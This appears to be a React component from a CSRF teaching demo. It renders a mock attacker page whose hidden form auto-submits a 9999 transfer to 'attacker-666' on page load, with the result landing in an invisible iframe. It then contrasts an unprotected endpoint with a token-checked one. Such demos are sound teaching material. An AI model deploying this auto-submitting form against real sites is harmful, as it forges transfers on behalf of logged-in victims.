'use client';

import { useEffect, useRef } from 'react';

// 😈 模拟"攻击者的第三方页面"：用户带着登录 Cookie 一打开，表单就自动提交到转账接口
export default function EvilPage() {
  const formRef = useRef<HTMLFormElement>(null);
  const mode = typeof window !== 'undefined'
    ? new URLSearchParams(window.location.search).get('mode') ?? 'vuln'
    : 'vuln';

  useEffect(() => { formRef.current?.submit(); }, []);

  return (
    <main className="container">
      <h1>😈 attacker.example.com</h1>
      <p className="dim">
        你以为这是一个有趣的猫咪网站，其实它刚刚（或正在）替你向转账接口提交一个隐藏表单。
        真实世界里这个页面在攻击者的域名上，请求会自动带上你在目标站的 Cookie。
      </p>
      <p className={mode === 'vuln' ? 'badge red' : 'badge green'}>
        {mode === 'vuln'
          ? '🔴 目标接口不校验 CSRF token → 转账会成功（响应在下方隐藏 iframe 里，可在 F12 Network 查看）'
          : '🟢 目标接口要求 CSRF token → 跨站表单拿不到 token，403 被拒'}
      </p>
      <p><a href="/demo/csrf">← 回到 CSRF 演示页</a></p>

      <form ref={formRef} method="POST" action={`/api/csrf?mode=${mode}`} target="hidden">
        <input type="hidden" name="to" value="attacker-666" />
        <input type="hidden" name="amount" value="9999" />
      </form>
      <iframe name="hidden" width={0} height={0} style={{ border: 0 }} />
    </main>
  );
}
